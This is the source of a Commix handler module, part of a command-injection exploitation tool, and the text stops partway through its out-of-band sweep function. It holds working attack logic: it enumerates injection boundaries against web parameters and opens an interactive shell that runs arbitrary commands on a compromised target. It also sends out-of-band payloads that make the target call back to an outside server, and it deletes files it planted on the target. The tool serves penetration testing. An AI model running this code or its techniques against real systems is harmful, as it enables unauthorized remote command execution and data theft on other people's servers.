#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2027 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import os
import re
import time
import string
import random
from src.core.parse import cmdline as menu
from src.utils import logs
from src.utils import settings
from src.utils import common
from src.utils import session_handler
from src.core.requests import requests
from src.core.requests import stability
from src.core.controller import checks
from src.core.controller import proof
from src.thirdparty.six.moves import urllib as _urllib
from src.core.controller import shell_options
from src.thirdparty.six.moves import html_parser as _html_parser
from src.core.controller import file_access
from src.core.controller import registry_access
from src.core.controller import enumeration
from src.core.controller import execution
from src.core.techniques.tempfile_based import tfb_handler

"""
Move a value already confirmed working (by another technique) to the front of a candidate list.
"""
def _prioritize(candidates, confirmed_value):
  if confirmed_value in candidates:
    return [confirmed_value] + [c for c in candidates if c != confirmed_value]
  return candidates

"""
Every (whitespace, prefix, suffix, separator) combination to try, in order.
"""
def _boundary_combinations(whitespaces, prefixes, suffixes, separators, keep_output=False, grammar_separators=None, wrappers=()):
  """
  Each boundary worth sending, once.

  A prefix that is itself a separator is dropped where it meets one, which every separator does -
  so from the second level up, every one of them arrives at the payload as the empty prefix that
  was already tried. Raising the level then buys re-sending what has been sent rather than asking
  anything new: at level three that is most of the combinations, over every technique alike.

  The suffix goes the same way. Against a payload that already closed itself, a separator suffix
  reads as ';;' or '&|' - no shell parses either - and a quote suffix balances only its own prefix.
  """
  # What the grammar calls a separator, which is not the same as what this target can chain on -
  # a suffix is dead against a closed payload either way.
  grammar_separators = separators if grammar_separators is None else grammar_separators
  # Asked of the function that puts the terminator there, so the two cannot drift apart.
  self_terminated = dict((separator, checks.terminate_payload("x", separator, keep_output) != "x") for separator in separators)
  header_place = checks.in_header_place()
  tried = set()
  for whitespace in whitespaces:
    for prefix in prefixes:
      for suffix in suffixes:
        for separator in separators:
          if suffix and self_terminated[separator] and suffix in grammar_separators:
            continue
          if suffix in settings.QUOTES and suffix != prefix:
            continue
          # A header value cannot carry a line break, so it would reach the target as the text '%0a'.
          if header_place and re.search(r"[\r\n]", prefix + separator + suffix):
            continue
          # The same rule the payload is built under, so what is compared is what would be sent.
          effective = "" if (prefix + separator) in settings.JUNK_COMBINATION else prefix
          boundary = (whitespace, effective, suffix, separator)
          if boundary in tried:
            continue
          tried.add(boundary)
          # Asked of every boundary rather than of the technique as a whole, which is the point of
          # the two options: '--technique' already chooses between techniques.
          if not checks.test_selected(whitespace, effective, suffix, separator):
            continue
          yield whitespace, prefix, suffix, separator
  # Behind all the others, so a sweep that stops early still sends what it did.
  for whitespace in whitespaces:
    for prefix, suffix in wrappers:
      for separator in separators:
        if separator in settings.WRAPPER_SEPARATORS and not (header_place and separator == "\n") and \
           checks.test_selected(whitespace, prefix, suffix, separator):
          yield whitespace, prefix, suffix, separator

"""
Put the boundaries the parameter's own value asks for first.

A value written as a number is rarely quoted in the command it ends up in, and one written as a
word often is - so which of the two shapes is tried first is worth taking from the value rather
than from the order the lists happen to carry. Worked out once per shape, for every parameter that
has it.
"""
def _order_by_value_shape(prefixes, suffixes):
  # Read off the parameter's own value, which is what the shape is a fact about. Where the sink
  # turned out not to need that value it has been stood in for by three random letters, and three
  # letters of the alphabet are alphabetic every time - so reading the stand-in put the quoted
  # boundaries first on every target that optimisation fired on, leaving the bare one last behind
  # four pairs and every separator of each. The value it stands for is kept, and is read instead;
  # where it was not kept, nothing is known about the shape and the lists are left as written.
  value = (settings.TESTABLE_VALUE or "").strip()
  if settings.VALUE_SKIPPED_EARLY:
    value = (settings.VALUE_SKIPPED_EARLY[0] or "").strip()
  elif settings.TESTABLE_VALUE_OPTIMIZED:
    return prefixes, suffixes
  if checks.is_digit(value):
    quoted_last = True
  elif value.isalpha():
    quoted_last = False
  else:
    return prefixes, suffixes
  key = (quoted_last, tuple(prefixes), tuple(suffixes))
  if key not in settings.BOUNDARY_ORDER_CACHE:
    # Sorted rather than split, so that what is not being moved keeps the order it was written in.
    quoted = lambda candidate: any(quote in candidate for quote in settings.QUOTES)
    settings.BOUNDARY_ORDER_CACHE[key] = (
      sorted(prefixes, key=lambda candidate: quoted(candidate) == quoted_last),
      sorted(suffixes, key=lambda candidate: quoted(candidate) == quoted_last)
    )
  return settings.BOUNDARY_ORDER_CACHE[key]

"""
Put a boundary combo another technique already confirmed for this parameter first.
"""
def _prioritize_confirmed_boundary(prefixes, suffixes, separators, whitespaces):
  prefixes, suffixes = _order_by_value_shape(prefixes, suffixes)
  _boundary = settings.CONFIRMED_BOUNDARY.get(settings.CHECKING_PARAMETER)
  if _boundary:
    _b_prefix, _b_suffix, _b_separator, _b_whitespace = _boundary
    """
    Settled for this parameter, not merely tried first.

    A technique that broke out of the string already answered which prefix and suffix this sink
    reads; the techniques after it are asked through that one rather than through one more ordering
    of the whole space, which is what the reference does once an injection has a boundary of its own.

    The separator is left to the sweep. It is not part of that answer here the way a prefix is: what
    chains at this sink is a question each technique settles for itself, and one that refuses an
    operator another proved - boolean-based will not take a bare '&' - still needs its own turn.
    """
    prefixes = [_b_prefix] if _b_prefix in prefixes else _prioritize(prefixes, _b_prefix)
    suffixes = [_b_suffix] if _b_suffix in suffixes else _prioritize(suffixes, _b_suffix)
    separators = _prioritize(separators, _b_separator)
    whitespaces = _prioritize(whitespaces, _b_whitespace)
  return prefixes, suffixes, separators, whitespaces

"""
Announce the technique about to be tested, re-checking tamper compatibility now that it and the target OS are known.
"""
def _announce_technique(injection_type, technique):
  settings.set_technique(technique)
  checks.tamper_scripts(stored_tamper_scripts=True)
  announced = (settings.CHECKING_PARAMETER, checks.technique_label(injection_type, technique))
  already_announced = settings.LAST_ANNOUNCED_TECHNIQUE == announced
  # A technique retried internally - the file-based search across writable-directory candidates,
  # most of all - would otherwise repeat the "Testing/Continue testing" line once per candidate.
  # Said once, the same way injection_process() already holds its own repeats back.
  if already_announced and settings.LAST_RESUMED_TECHNIQUE == announced:
    return
  if already_announced:
    settings.LAST_RESUMED_TECHNIQUE = announced
  checks.testing_technique_title(injection_type, technique)

"""
Hold an action back, with the kind of attack that was in force when it was registered.

What is deferred to quit() is run long after the technique that asked for it has finished, and the
next one may have set a different kind of attack in the meantime - so the flag travels with the
action rather than being read again when it finally runs.
"""
def _deferred_action(action, time_related_attack=None):
  if time_related_attack is None:
    time_related_attack = settings.TIME_RELATED_ATTACK
  # The scripts the finding was proved through travel with it too: every parameter tested after this
  # one gives back what this one adopted, and the output is read once they all have.
  tampers = checks.tamper_state()
  # And the shell it was found through: a run that tests for both ends on whichever it tried last.
  target_os = settings.TARGET_OS
  # And the place it was found in, which the parameters tested after it rewrite.
  place = checks.held_place_state()
  # The action itself, carrying the flag that was in force when it was held back.
  def run():
    settings.TIME_RELATED_ATTACK = time_related_attack
    settings.TARGET_OS = target_os
    checks.restore_tamper_state(tampers)
    checks.in_place_state(place, action)
  return run

# Register a post-detection action, run once at quit().
def _register_post_detection_action(action, time_related_attack=None):
  settings.PENDING_POST_DETECTION_ACTIONS.append(_deferred_action(action, time_related_attack))

# Register the single deferred '--os-shell' entry, run at quit().
def _register_os_shell_entry(action, time_related_attack=None):
  settings.PENDING_OS_SHELL_ENTRY = _deferred_action(action, time_related_attack)

"""
Keep a finding as the way to remove the files sent while looking for the document root. One that reads its
answer off the page is preferred, since it can also list what is left.
"""
def _register_unconfirmed_file_remover(injector, separator, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, technique):
  on_page = technique in (settings.INJECTION_TECHNIQUE.RESULTS_BASED, settings.INJECTION_TECHNIQUE.DYNAMIC_CODE)
  if settings.UNCONFIRMED_FILE_REMOVER is not None and not on_page:
    return

  def remove(paths):
    names = "".join(settings.SINGLE_WHITESPACE + path for path in paths)
    if on_page:
      injector.injection(separator, TAG, settings.DEL.strip() + names, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, interpreter, filename, technique)
      execute_cmd = execution.make_simple_execute_cmd(injector, separator, 0, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, 0, technique, "", results_based_injector=True)
      # The root directory is always there, so an answer without it is no answer.
      listed = str(execute_cmd("ls -d /" + names) or "").split()
      if "/" in listed:
        checks.forget_unconfirmed_files(paths, left=[path for path in paths if path in listed])
      return
    payload = checks.file_based_payloads().cmd_execution(separator, settings.DEL.strip() + names + settings.SINGLE_WHITESPACE + settings.COMMENT, paths[0].split("/")[-1])
    # Chained so that it runs whatever the command before it answered.
    if separator == "||" and payload.startswith(separator):
      payload = payload[1:]
    requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
    if checks.temp_file_left(separator, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, *paths, known="/") is False:
      checks.forget_unconfirmed_files(paths)

  def remove_all():
    paths = [path for path in settings.UNCONFIRMED_FILES if checks.plain_path(path)]
    for first in range(0, len(paths), settings.UNCONFIRMED_FILES_AT_ONCE):
      remove(paths[first:first + settings.UNCONFIRMED_FILES_AT_ONCE])

  settings.UNCONFIRMED_FILE_REMOVER = _deferred_action(remove_all, not on_page)

"""
Exit handler
"""
def exit_handler(no_result):
  if no_result:
    if settings.VERBOSITY_LEVEL == 0 and settings.LOAD_SESSION == None:
      """
      Every combination tried without one is the technique finished, so it is closed the way a
      technique that found something closes: a parameter that answers nothing would otherwise
      leave each of its techniques hanging on the dots it got to.
      """
      if settings.PROGRESS_LINE_OPEN:
        settings.RESPONSE_DELAYS = False
        # Unless what ran out of combinations is the '/tmp/' attempt, which hands the sweep back
        # rather than ending it: its line is left open for the boundaries the sweep returns to, so
        # the one technique is announced once and closed once, however many directories it took.
        if not settings.TEMPFILE_BASED_STATE:
          settings.print_data_to_stdout(" (done)")
      elif not settings.RESPONSE_DELAYS:
        settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
      else:
        settings.RESPONSE_DELAYS = False
    return False
  else :
    settings.print_data_to_stdout(settings.END_LINE.CR)

"""
Delete previous shells outputs.
"""
def delete_previous_shell(separator, TAG, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique, confirmed=False):
  if technique == settings.INJECTION_TECHNIQUE.FILE_BASED or technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
    if session_handler.check_file_deleted(url, technique, vuln_parameter, http_request_method):
      info_msg = "The file ('" + OUTPUT_TEXTFILE + "') used for command execution was already deleted from the target."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))
      return
    """
    Removed without being asked about.

    The file is a working command channel for whoever finds it next, and leaving one behind on a
    target is not something to make the operator opt out of - so what the run put there, the run
    takes away.
    """
    info_msg = "Cleaning up the file ('" + OUTPUT_TEXTFILE + "') used for command execution."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    from src.core.techniques.file_based import fb_injector as injector
    # What was sent elsewhere on the way to this file goes with it, where the finding is one that runs commands.
    others = [path for path in settings.UNCONFIRMED_FILES if checks.plain_path(path)][:settings.UNCONFIRMED_FILES_AT_ONCE] if confirmed else []
    also = "".join(settings.SINGLE_WHITESPACE + other for other in others)
    if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
      if settings.TARGET_OS == settings.OS.WINDOWS:
        cmd = settings.WIN_DEL + settings.WEB_ROOT + OUTPUT_TEXTFILE
      else:
        cmd = settings.DEL + settings.WEB_ROOT + OUTPUT_TEXTFILE + also + settings.SINGLE_WHITESPACE + settings.COMMENT
    else:
      if settings.TARGET_OS == settings.OS.WINDOWS:
        cmd = settings.WIN_DEL + OUTPUT_TEXTFILE
      else:
        cmd = settings.DEL + OUTPUT_TEXTFILE + also + settings.SINGLE_WHITESPACE + settings.COMMENT
    # Sent as the plain command, not through the interpreter the run was given: its wrapper writes
    # what the command prints into this very file after the command has run, so a delete came back
    # as an empty file, and the ' #' that ends the plain one swallows the wrapper's own closing
    # bracket - the shell then read a broken line and ran nothing at all.
    injector.injection(separator, TAG, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, None, filename, technique)
    # A temporary file has no address to be asked for on, so the finding it was written through is asked.
    if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
      left = checks.temp_file_left(separator, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, *others)
      if left is False:
        checks.forget_unconfirmed_files(others)
      elif left and others:
        # One of them is still there, so the file this finding wrote is asked for by itself.
        left = checks.temp_file_left(separator, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE)
      if left is not False:
        if left:
          warn_msg = "The file ('" + OUTPUT_TEXTFILE + "') is still on the target, so it does not appear to have been deleted. Remove it by hand."
        else:
          warn_msg = "The deletion of the file ('" + OUTPUT_TEXTFILE + "') could not be confirmed, so it may still be on the target."
        settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
        return
      if settings.VERBOSITY_LEVEL != 0:
        debug_msg = "The file ('" + OUTPUT_TEXTFILE + "') is no longer on the target, so the delete took."
        settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
      session_handler.mark_file_deleted(url, technique, vuln_parameter, http_request_method)
      return
    if others and checks.temp_file_left(separator, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, *others, known="/") is False:
      checks.forget_unconfirmed_files(others)
    # A delete that did not take must not be remembered as one, or the next run reports the file as
    # already gone while it is still being served.
    if checks.output_file_still_served():
      warn_msg = "The file ('" + OUTPUT_TEXTFILE + "') is still being served by the target, so it "
      warn_msg += "does not appear to have been deleted. Remove it by hand."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      return
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "The file ('" + OUTPUT_TEXTFILE + "') is no longer served by the target, so the "
      debug_msg += "delete took."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    session_handler.mark_file_deleted(url, technique, vuln_parameter, http_request_method)
    checks.forget_leftover_file(OUTPUT_TEXTFILE)


"""
The shared interactive shell loop, dispatching command execution through the given execute_cmd(cmd) callback.
"""
def pseudo_terminal_shell_generic(url, filename, technique, no_result, execute_cmd, cleanup=lambda: None, on_found_declined=lambda: None, force_enter=False, separator=""):
  try:
    checks.alert()
    go_back = False
    go_back_again = False
    while True:
      if go_back is True:
        break
      # --os-shell opens later, at quit().
      if force_enter:
        gotshell = settings.CHOICE_YES[0]
      else:
        gotshell = settings.CHOICE_NO[0]
        if menu.options.os_shell and settings.PENDING_OS_SHELL_ENTRY is None:
          _register_os_shell_entry(lambda: pseudo_terminal_shell_generic(url, filename, technique, no_result, execute_cmd, cleanup, on_found_declined, force_enter=True, separator=separator))
      if gotshell in settings.CHOICE_YES:
        settings.DETECTION_PHASE = False
        settings.EXPLOITATION_PHASE = True
        info_msg = "Enabling the command shell (type '?' for help)."
        settings.print_data_to_stdout(settings.print_info_msg(info_msg))
        info_msg = "Selected (default) mode: 'os_shell'."
        settings.print_data_to_stdout(settings.print_info_msg(info_msg))
        if settings.READLINE_ERROR:
          checks.no_readline_module()
        while True:
          if not settings.READLINE_ERROR:
            checks.tab_autocompleter()
          try:
            # Trimmed before anything else: the tab completer leaves a space behind the word it
            # completed, and that space would travel all the way into the payloads as part of the
            # command - visible there, and read back as output the command never produced.
            cmd = common.safe_input(settings.OS_SHELL).strip()
            # An empty line asks for nothing, so it is answered with a fresh prompt - it used to be
            # read as "switch to the mode you are already in", which only ever said so.
            if len(cmd) == 0:
              continue
            if cmd.lower() in settings.SHELL_OPTIONS or cmd.lower().split(" ", 1)[0] in ("use", "download", "upload"):
              if cmd.lower() == "quit" or cmd.lower() == "exit":
                cleanup()
              go_back, go_back_again = shell_options.check_option_generic(execute_cmd, cmd, go_back, go_back_again, filename, url, separator)
              if go_back and go_back_again is False:
                break
              if go_back and go_back_again:
                return True
            else:
              # execute_cmd() itself is responsible for logging the executed command.
              settings.USER_TYPED_CMD = cmd
              try:
                shell = execute_cmd(checks.uncommented_cmd(cmd))
              finally:
                settings.USER_TYPED_CMD = None
              if shell:
                settings.command_execution_output(shell)
              else:
                err_msg = common.invalid_cmd_output(cmd)
                settings.print_data_to_stdout(settings.print_error_msg(err_msg))
                if menu.options.abort_on_empty:
                  raise SystemExit(settings.EXIT_FAILURE)
          except KeyboardInterrupt:
            # Resume right back at the shell prompt - no need to re-ask to spawn one.
            checks.handle_exploitation_interrupt(filename, url)
            continue

      elif gotshell in settings.CHOICE_NO:
        # One combined question at the end, not per-technique.
        if no_result:
          return False
        on_found_declined()
        return True
      elif gotshell in settings.CHOICE_QUIT:
        cleanup()
        checks.quit(filename, url, hard_exit=False)
      else:
        common.invalid_option(gotshell)
        pass

  except KeyboardInterrupt:
    cleanup()
    checks.handle_exploitation_interrupt(filename, url)
    # Continue chosen - re-enter the shell fresh.
    return pseudo_terminal_shell_generic(url, filename, technique, no_result, execute_cmd, cleanup, on_found_declined=on_found_declined, separator=separator)

  except SystemExit:
    cleanup()
    settings.print_data_to_stdout(settings.END_LINE.CR)
    raise

  except EOFError:
    checks.EOFError_err_msg()
    cleanup()
    settings.print_data_to_stdout(settings.END_LINE.CR)
    # Return False to stop searching after this combination was already reported.
    return True

# Open a shell on the target, carried by whichever technique proved the injection.
def pseudo_terminal_shell(injector, separator, maxlen, TAG, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, interpreter, filename, technique, no_result, timesec, payload, OUTPUT_TEXTFILE, url_time_response):
  # Offer to remove whatever the technique left on the target before the run ends.
  def cleanup():
    # The file is on the target because the technique put it there, whatever the run then did with
    # it - so the offer to remove it does not wait on '--os-shell' having been the thing asked for.
    if technique == settings.INJECTION_TECHNIQUE.FILE_BASED or technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
      # Registered here, actually asked/run later at quit(), in the place the file was written through.
      # The place shared with what else is held back for this parameter, which keeps what those go on to learn.
      place = checks.held_place_state()
      settings.PENDING_FILE_CLEANUPS[OUTPUT_TEXTFILE] = lambda: checks.in_place_state(place, delete_previous_shell, separator, TAG, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique, True)
    _register_unconfirmed_file_remover(injector, separator, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, technique)

  # Registered on the way in, not only where the shell loop ends - a run that never opened one still
  # put the file there, and the shell offer being declined is not a reason to leave it behind.
  cleanup()

  # Run one command through the confirmed injection point, every time - a command the user gives is never answered out of the session.
  def execute_cmd(cmd):
    shell = None
    # Tried first, the created file read through whatever already tells this target's pages true
    # from false - cheaper than the delay below and, unlike it, safe to ask for concurrently.
    if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
      from src.core.techniques.tempfile_based import tfb_handler as oracle_handler
      shell = oracle_handler.oracle_extract(separator, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, TAG, cmd)
    if shell is None:
      # The time-related techniques' own wait; the others read their answer rather than time it.
      if settings.TIME_RELATED_ATTACK:
        time.sleep(timesec)
      # The main command injection exploitation.
      if settings.TIME_RELATED_ATTACK:
        if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
          check_exec_time, shell = injector.injection(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, url_time_response, technique)
        else:
          check_exec_time, shell = injector.injection(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique)
        # Export injection result
        checks.time_related_export_injection_results(cmd, separator, shell, check_exec_time)
      else:
        # Through the same reading every other command takes, so the form settled before the first
        # one holds in the shell as well, and each command is run once.
        def send(command):
          if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
            response = injector.injection(separator, TAG, command, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique)
          else:
            response = injector.injection(separator, TAG, command, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, interpreter, filename, technique)
          return injector.injection_results(response, TAG, command, technique, url, OUTPUT_TEXTFILE, timesec)
        shell = execution.read_command_output(send, technique, cmd)
    # Update logs with executed cmds and execution results.
    logs.executed_command(filename, cmd, shell)
    # Storing a known-incomplete result would serve it back as if it were the real output.
    if shell and not menu.options.ignore_session and not settings.INCOMPLETE_OUTPUT:
      session_handler.store_cmd(url, cmd, shell, vuln_parameter)
    return shell

  # The executor that reaches this point, kept for '--proof' to run its own experiment at the end.
  # A technique that answers in time is given the boundary instead, so the proof can time one
  # request of its own rather than the extraction wrapper built on top of it.
  proof.register(technique, vuln_parameter, http_request_method, execute_cmd,
                 boundary=(separator, prefix, suffix, whitespace, url, timesec))

  return pseudo_terminal_shell_generic(url, filename, technique, no_result, execute_cmd, cleanup, separator=separator)

"""
Retry value-skip using the confirmed exploit's own delay signal.
"""
def probe_skip_testable_value_post_detection(separator, timesec, http_request_method, url, vuln_parameter, whitespace, url_time_response, technique, prefix, TAG=None, OUTPUT_TEXTFILE=None):
  if settings.TESTABLE_VALUE_OPTIMIZED or not settings.TESTABLE_VALUE:
    return url, prefix
  # Asked through the oracle where this boundary already has one calibrated - a plain yes/no costs
  # nothing to wait for, where the delay-based probe below would otherwise be the first timed
  # comparison of a run that never needed one anywhere else. The same question calibration already
  # answered correctly, not a bare "1==1": that shape was never itself calibrated, and a page that
  # only distinguishes true from false by what a file-read prints would read it as no answer at all.
  oracle_probe = False
  if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and TAG and OUTPUT_TEXTFILE:
    from src.core.techniques.tempfile_based import tfb_handler as oracle_handler
    oracle_probe = oracle_handler.oracle_active(url, vuln_parameter, separator)
  if oracle_probe:
    payload = checks.tempfile_based_payloads().oracle_decision(separator, TAG, len(TAG), OUTPUT_TEXTFILE, holds=True)
  elif technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
    payload = checks.time_based_payloads().condition_check(separator, "1 -eq 1", timesec, http_request_method)
  else:
    payload = checks.tempfile_based_payloads().condition_check(separator, "1 -eq 1", timesec, http_request_method)
  if payload is None:
    return url, prefix

  marker = settings.TESTABLE_VALUE + settings.INJECT_TAG
  in_data = bool(menu.options.data) and marker in menu.options.data
  in_url = marker in url
  if not in_data and not in_url:
    return url, prefix

  from src.core.requests import stability
  placeholder = ''.join(random.choice(string.ascii_uppercase) for _ in range(3))
  original_data = menu.options.data
  original_url = url
  original_value = settings.TESTABLE_VALUE
  if in_data:
    menu.options.data = menu.options.data.replace(marker, placeholder + settings.INJECT_TAG)
  else:
    url = url.replace(marker, placeholder + settings.INJECT_TAG)
  settings.TESTABLE_VALUE = placeholder
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = ("Asking the oracle against" if oracle_probe else "Replaying the delay against") + \
                " the random value '" + placeholder + "', to check if the real one is needed."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  """
  Sent inside the boundary the finding was made with, not bare.

  A separator breaks out of a shell on its own, so an empty prefix and suffix cost the command sink
  nothing - but for an evaluation sink the boundary is the prefix and suffix, and without them the
  payload lands in the string as text that is never evaluated. The probe then always reads "no
  delay", and the optimisation it exists to make is never taken.
  """
  confirmed = settings.CONFIRMED_BOUNDARY.get(settings.CHECKING_PARAMETER)
  probe_prefix, probe_suffix = (confirmed[0], confirmed[1]) if confirmed else ("", "")
  try:
    if oracle_probe:
      from src.core.techniques.boolean_based import bb_injector
      answer, _ = bb_injector.answer(payload, probe_prefix, probe_suffix, whitespace, http_request_method, url, vuln_parameter)
      succeeded = answer is True
    else:
      before = stability.requests_sent()
      exec_time, _, _, _, _ = requests.perform_injection(probe_prefix, probe_suffix, whitespace, payload, vuln_parameter, http_request_method, url)
      succeeded = not stability.request_was_retried(before) and checks.time_related_shell(exec_time, timesec)
  except Exception:
    succeeded = False

  if not succeeded:
    menu.options.data = original_data
    settings.TESTABLE_VALUE = original_value
    return original_url, prefix

  settings.TESTABLE_VALUE_OPTIMIZED = True
  settings.TESTABLE_VALUE_STOOD_IN_FOR = original_value
  session_handler.import_testable_value_status(url, vuln_parameter, http_request_method, placeholder)
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "The real parameter value is not required, so it is skipped for faster requests."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  """
  Hand back the boundary itself, rather than nothing at all.

  The caller's prefix still has the old value baked into it, so it cannot be kept - but an empty one
  can only be right where the separator is what breaks in. An evaluation sink is reached through the
  prefix, and dropping it leaves every payload after this sitting in the string as text.
  """
  return url, probe_prefix

"""
Fire every boundary/transport candidate without waiting, then poll once for the results.
"""
def do_oob_process(url, timesec, filename, http_request_method, injection_type, technique):

  from src.core.techniques.oob import oob_payloads as payloads

  channel = checks.init_oob_channel()
  if channel is None:
    return False

  # Exploit the confirmed out-of-band boundary, once a client on the target has been found to reach back.
  def _exploit(separator, prefix, suffix, whitespace, vuln_parameter, transport, TAG):
    from src.core.techniques.oob import oob_injector as oob_inj
    settings.OOB_TRANSPORT = transport
    if not oob_inj.can_execute():
      alternatives = payloads.exfiltration_alternatives(transport)
      warn_msg = "Only the '" + transport + "' client reached the out-of-band server"
      if alternatives:
        warn_msg += " (" + ", ".join("'" + candidate + "'" for candidate in alternatives) + " did not)"
      warn_msg += ", so the injection point is confirmed but its output cannot be retrieved. "
      warn_msg += "Try '--oob-scheme' or an '--oob-server' the target can reach over HTTP(S)."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      return True
    cmd = maxlen = OUTPUT_TEXTFILE = ""
    interpreter = menu.options.interpreter
    _register_post_detection_action(lambda: enumeration.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, 0, technique))
    _register_post_detection_action(lambda: file_access.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, 0, technique))
    _register_post_detection_action(lambda: registry_access.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, 0, technique))
    if menu.options.os_cmd:
      # Run the command given with '--os-cmd', once, whichever technique got there first.
      def _run_os_cmd():
        if settings.OS_CMD_DONE:
          return
        settings.OS_CMD_DONE = True
        settings.DETECTION_PHASE = False
        settings.EXPLOITATION_PHASE = True
        enumeration.single_os_cmd_exec(separator, "", TAG, menu.options.os_cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, "", interpreter, filename, 0, technique)
      _register_post_detection_action(_run_os_cmd)
    oob_pseudo_terminal_shell(separator, prefix, suffix, whitespace, vuln_parameter, http_request_method, url, filename, technique, transport)
    return True

  stored_row = settings.STORED_TECHNIQUES.get(technique) if settings.LOAD_SESSION else None
  if stored_row:
    try:
      url, technique, injection_type, separator, shell, vuln_parameter, prefix, suffix, TAG, interpreter, payload, http_request_method, url_time_response, timesec, exec_time, output_length, is_vulnerable = session_handler.apply_stored_technique(stored_row, url)
      url, prefix = session_handler.reapply_testable_value(url, vuln_parameter, http_request_method, prefix)
      checks.check_for_stored_tamper(payload)
      settings.OOB_STATE = True
      settings.OOB_EVAL = payloads.is_eval(payload)
      return _exploit(separator, prefix, suffix, settings.WHITESPACES[0], vuln_parameter, payloads.transport_of(payload), TAG)
    except TypeError:
      checks.error_loading_session_file()
    except session_handler.StoredWebRootConflict:
      pass

  _announce_technique(injection_type, technique)

  # A command sink first, then an evaluation sink - the channel proves either one.
  if menu.options.eval_sink:
    sinks = [(True, settings.INJECTION_TYPE.BLIND_CE, payloads.eval_prefixes(), settings.EVAL_SUFFIXES, settings.EVAL_SEPARATORS)]
  else:
    sinks = [(False, injection_type, settings.PREFIXES, settings.SUFFIXES, checks.chainable_separators(settings.SEPARATORS))]

  for is_eval, sink_type, sink_prefixes, sink_suffixes, sink_separators in sinks:
    settings.OOB_EVAL = is_eval
    found = _oob_sweep(is_eval, sink_type, sink_prefixes, sink_suffixes, sink_separators,
                       url, timesec, filename, http_request_method, technique, channel, payloads, _exploit)
    if found:
      return found
  settings.OOB_EVAL = False
  # Every sink is exhausted, so close the progress line the way the other techniques do.
  checks.injection_process(injection_type, technique, done=True)
  return False

# Try each boundary against the channel until one of them calls back.
def _oob_sweep(is_eval, injection_type, prefixes, suffixes, separators, url, timesec, filename, http_request_method, technique, channel, payloads, _exploit):

  checks.prime_whitespace_tampers()
  whitespaces = checks.whitespaces_left(technique)
  prefixes, suffixes, separators, whitespaces = _prioritize_confirmed_boundary(prefixes, suffixes, separators, whitespaces)

  transports = payloads.transports()

  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Testing for out-of-band interactions on a unique hostname per payload."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))

  TAG = ''.join(random.choice(string.ascii_uppercase) for i in range(6))
  combinations = list(_boundary_combinations(whitespaces, prefixes, suffixes, separators, grammar_separators=checks.grammar_separators()))
  total = len(combinations) * len(transports)
  i = 0

  # Boundary-major, so that the first boundary that works reveals its transport at the same time,
  # instead of paying a whole sweep to learn that the target has no curl.
  fired = []
  winner = None
  for whitespace, prefix, suffix, separator in combinations:
    # A confirmed point that nothing can be run through is kept, but the sweep goes on looking for
    # one that can be - another boundary may well chain.
    if winner is not None and _oob_usable(winner, payloads):
      break
    for transport in transports:
      # The background poller may already have brought an earlier probe's interaction in, in which
